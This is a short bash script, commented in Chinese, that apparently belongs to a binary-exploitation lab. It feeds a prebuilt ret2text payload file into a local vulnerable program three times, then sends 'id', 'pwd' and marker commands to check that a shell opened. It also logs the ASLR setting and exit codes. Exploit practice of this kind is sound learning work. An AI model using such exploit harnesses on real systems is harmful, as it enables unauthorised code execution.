#!/usr/bin/env bash
# 复现 ret2text 的 3 次利用，保留与 logs/2026-12-10-05 相同的分段写入方式。
# 用法：在 experiments/01-ret2text 下执行 ./src/run_trials.sh
set -u
cd "$(dirname "$0")/.." || exit 1

if [ ! -x work/ret2text ]; then
    echo "work/ret2text 不存在或不可执行" >&2
    exit 1
fi
if [ ! -f work/payload-ret2text.bin ]; then
    echo "work/payload-ret2text.bin 不存在" >&2
    exit 1
fi

echo "ASLR: $(cat /proc/sys/kernel/randomize_va_space)"
for i in 1 2 3; do
    echo
    echo "## trial $i"
    set +e
    { cat work/payload-ret2text.bin; sleep 1; printf 'echo PWNED; id; pwd; echo SHELL_OK; exit\n'; } \
        | timeout 10 ./work/ret2text
    rc=${PIPESTATUS[1]}
    echo
    echo "trial $i rc=$rc"
    set -e
done
